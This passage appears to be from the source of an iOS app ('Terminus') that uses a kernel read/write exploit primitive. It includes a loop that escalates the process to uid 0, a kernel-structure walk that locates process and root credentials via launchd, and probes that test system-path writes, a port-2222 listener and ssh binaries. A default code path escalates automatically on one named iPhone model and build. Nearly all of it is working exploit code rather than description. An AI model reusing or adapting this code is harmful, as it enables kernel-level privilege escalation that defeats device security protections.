                (uint32_t)geteuid(), (uint32_t)getgid()]];
            ++attempts;
            if (newUID == 0) break;
        }
    } else {
        [self append:@"WRITE aborted: credential du processus illisible"];
    }
    [self append:[NSString stringWithFormat:
        @"WRITE ESCALATION done attempts=%u candidates=%u root=%d uid0=%u",
        attempts, candidates, newUID == 0 ? 1 : 0, currentUID]];

    // ---- 7. Matrice de capacites ----
    [self runCapabilityMatrix];

    krw_kread_bulk_session_end();
    return newUID == 0 ? KRWStatusOK : KRWStatusVerificationFailed;
}

- (void)runCapabilityMatrix
{
    [self append:[NSString stringWithFormat:
        @"CAP uid=%u euid=%u gid=%u", (uint32_t)getuid(), (uint32_t)geteuid(),
        (uint32_t)getgid()]];

    NSArray<NSString *> *paths = @[
        @"/private/var/mobile/krw_cap.txt",
        @"/private/var/tmp/krw_cap.txt",
        @"/private/var/mobile/Media/krw_cap.txt",
        @"/private/var/mobile/Library/krw_cap.txt",
        @"/private/var/db/krw_cap.txt",
        @"/usr/local/krw_cap.txt",
    ];
    for (NSString *path in paths) {
        int fd = open(path.fileSystemRepresentation,
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);
        int err = errno;
        [self append:[NSString stringWithFormat:
            @"CAP write %@ fd=%d errno=%d", path, fd, err]];
        if (fd >= 0) {
            close(fd);
            unlink(path.fileSystemRepresentation);
        }
    }

    int listener = socket(AF_INET, SOCK_STREAM, 0);
    if (listener < 0) {
        [self append:[NSString stringWithFormat:@"CAP socket errno=%d", errno]];
    } else {
        struct sockaddr_in address;
        memset(&address, 0, sizeof(address));
        address.sin_len = sizeof(address);
        address.sin_family = AF_INET;
        address.sin_port = htons(2222);
        address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        int bound = bind(listener, (struct sockaddr *)&address,
                         sizeof(address));
        [self append:[NSString stringWithFormat:
            @"CAP bind 127.0.0.1:2222 rc=%d errno=%d", bound, errno]];
        if (bound == 0) {
            [self append:[NSString stringWithFormat:
                @"CAP listen rc=%d errno=%d", listen(listener, 4), errno]];
        }
        close(listener);
        listener = socket(AF_INET, SOCK_STREAM, 0);
        if (listener >= 0) {
            memset(&address, 0, sizeof(address));
            address.sin_len = sizeof(address);
            address.sin_family = AF_INET;
            address.sin_port = htons(2222);
            address.sin_addr.s_addr = htonl(INADDR_ANY);
            bound = bind(listener, (struct sockaddr *)&address,
                         sizeof(address));
            [self append:[NSString stringWithFormat:
                @"CAP bind 0.0.0.0:2222 rc=%d errno=%d", bound, errno]];
            close(listener);
        }
    }

    NSArray<NSString *> *binaries = @[
        @"/bin/sh", @"/bin/ls", @"/usr/bin/ssh", @"/usr/sbin/sshd",
        @"/usr/bin/dropbear", @"/var/jb/usr/sbin/sshd",
    ];
    for (NSString *binary in binaries) {
        [self append:[NSString stringWithFormat:
            @"CAP exec %@ exists=%d", binary,
            access(binary.fileSystemRepresentation, X_OK) == 0]];
    }

    NSString *profile = [[NSBundle mainBundle]
        pathForResource:@"embedded" ofType:@"mobileprovision"];
    [self append:[NSString stringWithFormat:@"CAP mobileprovision=%@",
        profile ?: @"absent"]];
}

- (int)runChainProbe
{
    KRWInfo info = krw_info();
    uint32_t currentUID = (uint32_t)getuid();

    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"CHAIN bulk session begin failed: %@", krw_last_error()]];
        return status;
    }

    uint64_t kernelMagic = 0;
    int magicStatus = krw_kreadbuf(info.kernelBase, &kernelMagic,
                                   sizeof(kernelMagic));
    [self append:[NSString stringWithFormat:
        @"CHAIN guard kernel_base=%@ magic=0x%08x status=%d slide=0x%llx "
        @"uid=%u",
        [NSString stringWithFormat:@"%#llx", info.kernelBase],
        (uint32_t)(kernelMagic & 0xffffffffULL), magicStatus,
        info.kernelSlide, currentUID]];
    if (magicStatus != KRWStatusOK ||
        (kernelMagic & 0xffffffffULL) != 0xfeedfacfULL) {
        [self append:@"CHAIN aborted: kernel base magic invalid"];
        return KRWStatusVerificationFailed;
    }

    pid_t wanted = getpid();
    NSString *pidText = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_HASH_PID"];
    if (pidText.length) {
        wanted = (pid_t)atoi(pidText.UTF8String);
    }

    uint64_t ro = 0, next = 0, proc = 0, task = 0, thread = 0, credential = 0;
    BOOL resolved = [self chainResolve:wanted ro:&ro next:&next proc:&proc
                                  task:&task thread:&thread
                             credential:&credential];
    [self append:[NSString stringWithFormat:
        @"CHAIN3 resolve pid=%d ok=%d ro=%#llx next=%#llx proc=%#llx "
        @"task=%#llx thread=%#llx credential=%#llx",
        wanted, (int)resolved, ro, next, proc, task, thread, credential]];

    if (resolved) {
        [self chainDump:@"C" base:ro bytes:0x40];
        [self chainDump:@"T" base:next bytes:0x60];
        [self chainDump:@"P" base:proc bytes:0x80];
    }

    // Credential root : le processus qui tourne en uid 0 (pid 1 = launchd).
    uint64_t rootRo = 0, rootNext = 0, rootProc = 0, rootTask = 0;
    uint64_t rootThread = 0, rootCredential = 0;
    BOOL haveRoot = [self chainResolve:1 ro:&rootRo next:&rootNext
                                   proc:&rootProc task:&rootTask
                                 thread:&rootThread
                             credential:&rootCredential];
    [self append:[NSString stringWithFormat:
        @"CHAIN3 root credential=%#llx found=%d notre credential=%#llx "
        @"racine_plus_grande=%d",
        rootCredential, haveRoot, credential,
        (haveRoot && rootCredential > credential) ? 1 : 0]];

    // --- CHAIN4 diagnostic (read-only, no writes) ---
    uint64_t c4c = 0, c4t = 0, c4p = 0, c4thread = 0, c4tro = 0, c4cred = 0;
    BOOL c4ok = [self chainResolveFull:getpid() c:&c4c t:&c4t p:&c4p
                                thread:&c4thread tro:&c4tro
                            credential:&c4cred];
    [self append:[NSString stringWithFormat:
        @"CHAIN4_DRYRUN pid=%d ok=%d proc=%#llx task=%#llx thread=%#llx "
        @"tro=%#llx credential=%#llx",
        getpid(), c4ok, c4p, c4t, c4thread, c4tro, c4cred]];
    if (c4p) {
        uint64_t procRo4 = 0, procCred4 = 0;
        krw_kreadbuf(c4p + 0x18, &procRo4, sizeof(procRo4));
        if ([self chainLooksLikeKernelPointer:procRo4]) {
            krw_kreadbuf(procRo4 + 0x30, &procCred4, sizeof(procCred4));
        }
        uint64_t target4 = [self chainLooksLikeKernelPointer:c4cred]
            ? c4cred : procCred4;
        [self append:[NSString stringWithFormat:
            @"CHAIN4_DRYRUN proc_ro=%#llx proc_cred=%#llx target=%#llx",
            procRo4, procCred4, target4]];
        if ([self chainLooksLikeKernelPointer:target4]) {
            uint8_t w4[0x60];
            memset(w4, 0, sizeof(w4));
            int wst = krw_kreadbuf(target4, w4, sizeof(w4));
            [self append:[NSString stringWithFormat:
                @"CHAIN4_DRYRUN ucred read status=%d", wst]];
            uint32_t uid4 = currentUID;
            for (unsigned off = 0; off + 8 <= sizeof(w4); off += 8) {
                uint64_t word = 0;
                memcpy(&word, w4 + off, 8);
                uint32_t low4 = (uint32_t)(word & 0xffffffffULL);
                [self append:[NSString stringWithFormat:
                    @"CHAIN4_DRYRUN ucred+%#x = %#llx%@", off, word,
                    low4 == uid4 ? @" <-- UID MATCH" : @""]];
            }
        }
    }

    return KRWStatusOK;
}

- (int)runGlobalProbe
{
    NSString *raw = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_GLOBAL_CANDIDATES"];
    NSString *derefFlag = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_GLOBAL_DEREF"];
    BOOL deref = [derefFlag isEqualToString:@"1"];
    if (!raw.length) {
        [self append:@"GLOBAL probe: KRW_GLOBAL_CANDIDATES is empty"];
        return KRWStatusInvalidArgument;
    }
    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    // Plage de l'image du noyau : une valeur qui y pointe n'est pas un
    // `struct proc` (ceux-ci sont dans le heap).
    const uint64_t imageLow = 0xfffffff007000000ULL;
    const uint64_t imageHigh = 0xfffffff00bb00000ULL;

    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"GLOBAL bulk session begin failed: %@", krw_last_error()]];
        return status;
    }
    // Garde-fou : sans en-tete Mach-O valide a la base de l'image, le
    // slide ou la route de lecture ne sont pas fiables, et dereferencer
    // une valeur arbitraire pourrait tuer le noyau.  On abandonne
    // avant tout dereferencement.
    uint64_t kernelMagic = 0;
    int magicStatus = krw_kreadbuf(info.kernelBase, &kernelMagic,
                                      sizeof(kernelMagic));
    [self append:[NSString stringWithFormat:
        @"GLOBAL guard kernel_base=%@ magic=0x%08x status=%d slide=0x%llx",
        [NSString stringWithFormat:@"%#llx", info.kernelBase],
        (uint32_t)(kernelMagic & 0xffffffffULL), magicStatus, slide]];
    if (magicStatus != KRWStatusOK ||
        (kernelMagic & 0xffffffffULL) != 0xfeedfacfULL) {
        [self append:@"GLOBAL probe aborted: kernel base magic invalid"];
        return KRWStatusVerificationFailed;
    }

    unsigned index = 0;
    for (NSString *part in [raw componentsSeparatedByString:@","]) {
        NSString *trimmed = [part stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (!trimmed.length) continue;
        uint64_t staticAddress = strtoull(trimmed.UTF8String, NULL, 0);
        uint64_t runtimeAddress = staticAddress + slide;
        uint64_t value = 0;
        int readStatus = krw_kreadbuf(runtimeAddress, &value, sizeof(value));
        if (readStatus != KRWStatusOK) {
            [self append:[NSString stringWithFormat:
                @"GLOBAL[%u] %@ read failed: %@", index, trimmed,
                krw_last_error()]];
            ++index;
            continue;
        }
        uint64_t canonical = RCCanonicalKernelPointer(value);
        // Un `struct proc` vit dans le heap : son pointeur n'est ni dans
        // l'image du noyau, ni nul.
        BOOL plausible = RCIsCanonicalKernelPointer(canonical) &&
            (canonical < imageLow || canonical > imageHigh);
        [self append:[NSString stringWithFormat:
            @"GLOBAL[%u] static=%@ runtime=%@ value=%@ canonical=%@ heap=%d",
            index, trimmed, [NSString stringWithFormat:@"%#llx", runtimeAddress],
            [NSString stringWithFormat:@"%#llx", value],
            [NSString stringWithFormat:@"%#llx", canonical], plausible]];
        if (deref && plausible) {
            uint32_t pid = 0;
            char name[17] = {0};
            int pidStatus = krw_kreadbuf(canonical + 0x60, &pid, sizeof(pid));
            int nameStatus = krw_kreadbuf(canonical + 0x56d, name, 16);
            if (pidStatus == KRWStatusOK && nameStatus == KRWStatusOK) {
                NSString *label = [NSString stringWithUTF8String:name] ?: @"?";
                [self append:[NSString stringWithFormat:
                    @"GLOBAL[%u] proc? pid=%u comm=%@", index, pid, label]];
            } else {
                [self append:[NSString stringWithFormat:
                    @"GLOBAL[%u] proc read failed pid=%d name=%d", index,
                    pidStatus, nameStatus]];
            }
        }
        ++index;
    }

    int endStatus = krw_kread_bulk_session_end();
    if (endStatus != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"GLOBAL bulk session end failed: %@", krw_last_error()]];
        return endStatus;
    }
    return KRWStatusOK;
}

- (void)run
{
    if (self.running) return;
    self.running = YES;
    self.runButton.enabled = NO;
    self.output.text = self.headerText;
    [self.runButton setTitle:@"INITIALIZING" forState:UIControlStateNormal];
    [self appendStage:@"1/2  Initialize"];
    [self append:@"Resolving KASLR and preparing the kernel primitive."];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
        BOOL kaslrOnly = [arguments containsObject:@"--kaslr-only"];
        BOOL standardProofDuringInit =
            [arguments containsObject:@"--krw-proof"];
        BOOL bulkProofDuringInit =
            [arguments containsObject:@"--fast-bulk-rw-proof"];
        BOOL proofDuringInit = standardProofDuringInit || bulkProofDuringInit;
        krw_log_block_t logger = ^(NSString *line) {
            [self appendLog:line];
        };
        fprintf(stderr, "INIT: calling krw_init\n");
        int status = krw_init(logger);
        fprintf(stderr, "INIT: krw_init returned %d\n", status);

        if (status == KRWStatusSlideStaged) {
            if (kaslrOnly) {
                [self appendStage:@"PASS"];
                [self append:@"KASLR slide resolved and cached for this boot."];
                [self finish:KRWStatusOK];
                return;
            }
            [self append:@"KASLR slide cached. Continuing initialization."];
            status = krw_init(logger);
        }
        if (status != KRWStatusOK) {
            fprintf(stderr, "INIT: FAIL status=%d error=%s\n", status,
                [krw_last_error() UTF8String]);
            [self appendStage:@"FAIL"];
            [self append:krw_last_error() ?: @"Initialization failed."];
            [self finish:status];
            return;
        }
        fprintf(stderr, "INIT: OK\n");

        if ([arguments containsObject:@"--bulk-api-proof"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  bulk public API read"];
            int bulkStatus = [self runBulkAPIProof];
            if (bulkStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:bulkStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"Bulk public API read passed."];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--duo"] ||
            [arguments containsObject:@"--duo-stage"]) {
            NSInteger stage = 5;
            NSUInteger stageIndex =
                [arguments indexOfObject:@"--duo-stage"];
            if (stageIndex != NSNotFound && stageIndex + 1 < arguments.count) {
                stage = [arguments[stageIndex + 1] integerValue];
            }
            if (stage < 1) stage = 1;
            if (stage > 6) stage = 6;
            [self setRunTitle:@"TESTING"];
            [self appendStage:[NSString stringWithFormat:
                @"2/2  duo stage %ld", (long)stage]];
            int duoStatus = [self runDuoStage:stage];
            if (duoStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:duoStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"Duo remote call finished."];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--proc-list-probe"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  process list probe"];
            int probeStatus = [self runProcListProbe];
            if (probeStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:probeStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"Process list probe finished."];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--hash-probe"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  PID hash probe"];
            int hashStatus = [self runHashProbe];
            if (hashStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:hashStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"PID hash probe finished."];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--zero-escalate"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  zero escalation"];
            int zeroStatus = [self runZeroEscalate];
            if (zeroStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:zeroStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"Zero escalation complete: uid=0"];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--write-test-probe"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  write test probe"];
            int writeProbeStatus = [self runWriteTestProbe];
            if (writeProbeStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:writeProbeStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"Write test probe finished."];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--chain-probe"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  chain probe"];
            int chainStatus = [self runChainProbe];
            if (chainStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:chainStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"Chain probe finished."];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--global-probe"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  global candidate probe"];
            int globalStatus = [self runGlobalProbe];
            if (globalStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:globalStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"Global candidate probe finished."];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--proc-leak-probe"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  process leak probe"];
            int leakStatus = [self runProcLeakProbe];
            if (leakStatus != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self finish:leakStatus];
                return;
            }
            [self appendStage:@"PASS"];
            [self append:@"Process leak probe finished."];
            [self finish:KRWStatusOK];
            return;
        }
        if ([arguments containsObject:@"--socket-probe"]) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:@"2/2  socket target probe"];
            int spStatus = [self runSocketTargetProbe];
            [self appendStage:spStatus == KRWStatusOK ? @"PASS" : @"FAIL"];
            [self finish:spStatus];
            return;
        }

        NSString *machine = [SystemValue("hw.machine") lowercaseString];
        NSString *build = SystemValue("kern.osversion");

        // On iPhone17,2 / 24A446 (our target device), default to the
        // integral 4-phase probe instead of the conformance suite.
        if ([machine isEqualToString:@"iphone17,2"] &&
            [build isEqualToString:@"24A446"]) {
            fprintf(stderr, "DEFAULT: iPhone17,2-24A446 detected, running integral probe\n");
            [self setRunTitle:@"ESCALATE"];
            [self appendStage:@"2/2  integral probe (4 phases)"];
            int zeroStatus = [self runZeroEscalate];
            [self appendStage:zeroStatus == KRWStatusOK ? @"ROOT" : @"MEASURED"];
            [self append:[NSString stringWithFormat:
                @"Integral probe done status=%d uid=%u",
                zeroStatus, (uint32_t)getuid()]];
            [self finish:zeroStatus];
            return;
        }

        // Socket target addresses for 24A446 are already in kSocketTargets.
        // Skip the automatic scan and fall through to the regression suite.

        // A zero read guard is reported only after this session has opened
        // its socket carrier and stopped ANE. Select its cleanup path from
        // that live state rather than from a fixed device name.
        KRWInfo sessionInfo = krw_info();
        BOOL stableSocket = sessionInfo.primitiveReadSize == sizeof(uint64_t) &&
            sessionInfo.sourceGuardSize == 0;
        NSString *suite = @"kernel I/O conformance";
        if (stableSocket) {
            suite = @"stable socket regression";
        } else if (bulkProofDuringInit) {
            suite = @"bulk regression";
        } else if ([machine isEqualToString:@"iphone19,4"] &&
                   [build isEqualToString:@"24A94425"]) {
            suite = @"libkrw conformance";
        }
        fprintf(stderr, "SUITE: %s stableSocket=%d proofDuringInit=%d\n",
            [suite UTF8String], stableSocket, proofDuringInit);
        if (stableSocket || !proofDuringInit) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:[NSString stringWithFormat:@"2/2  %@", suite]];
            [self append:stableSocket ?
                @"Checking a kernel read, write, restore, and 128 socket reads." :
                @"Verifying read, write, allocation and exact restore."];
            fprintf(stderr, "PROBE: running krw_run_probe\n");
            status = krw_run_probe();
            fprintf(stderr, "PROBE: krw_run_probe returned %d\n", status);
            if (status != KRWStatusOK) {
                NSString *proofError = [krw_last_error() copy];
                fprintf(stderr, "PROBE: FAIL %s\n", [proofError UTF8String]);
                if (stableSocket) {
                    int closeStatus = krw_deinit();
                    if (closeStatus != KRWStatusOK) {
                        [self append:[NSString stringWithFormat:
                            @"Cleanup failed: %@", krw_last_error()]];
                    }
                }
                [self appendStage:@"FAIL"];
                [self append:proofError ?: @"Conformance failed."];
                [self finish:status];
                return;
            }
        }

        KRWInfo info = krw_info();
        if (stableSocket) {
            fprintf(stderr, "DEINIT: closing socket carrier\n");
            status = krw_deinit();
            if (status != KRWStatusOK) {
                fprintf(stderr, "DEINIT: FAIL %s\n",
                    [krw_last_error() UTF8String]);
                [self appendStage:@"FAIL"];
                [self append:[NSString stringWithFormat:
                    @"Socket cleanup failed: %@", krw_last_error()]];
                [self finish:status];
                return;
            }
            fprintf(stderr, "DEINIT: OK\n");
        }
        [self appendStage:@"PASS"];
        fprintf(stderr, "RESULT: PASS suite=%s base=0x%llx slide=0x%llx caps=0x%llx\n",
            [suite UTF8String], info.kernelBase, info.kernelSlide,
            info.capabilities);
        [self append:[NSString stringWithFormat:@"%@ passed.", suite]];
        [self append:[NSString stringWithFormat:
            @"Kernel base: %#llx\nKernel slide: %#llx\nCapabilities: %#llx",
            info.kernelBase, info.kernelSlide, info.capabilities]];
        [self finish:KRWStatusOK];
    });
}

@end


@interface TerminusSceneDelegate : UIResponder <UIWindowSceneDelegate>
@property(nonatomic) UIWindow *window;
@end

@implementation TerminusSceneDelegate

- (void)scene:(UIScene *)scene
    willConnectToSession:(UISceneSession *)session
                 options:(UISceneConnectionOptions *)options
{
    (void)session;
    (void)options;
    if (![scene isKindOfClass:UIWindowScene.class]) return;

    self.window = [[UIWindow alloc] initWithWindowScene:(UIWindowScene *)scene];
    self.window.rootViewController = [TerminusViewController new];
    [self.window makeKeyAndVisible];
}

@end


@interface TerminusAppDelegate : UIResponder <UIApplicationDelegate>
@end

@implementation TerminusAppDelegate

- (BOOL)application:(UIApplication *)application
    didFinishLaunchingWithOptions:(NSDictionary *)options
{
    (void)options;
    application.idleTimerDisabled = YES;
    return YES;
}

@end


int main(int argc, char *argv[])
{
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil,
            NSStringFromClass(TerminusAppDelegate.class));
    }
}
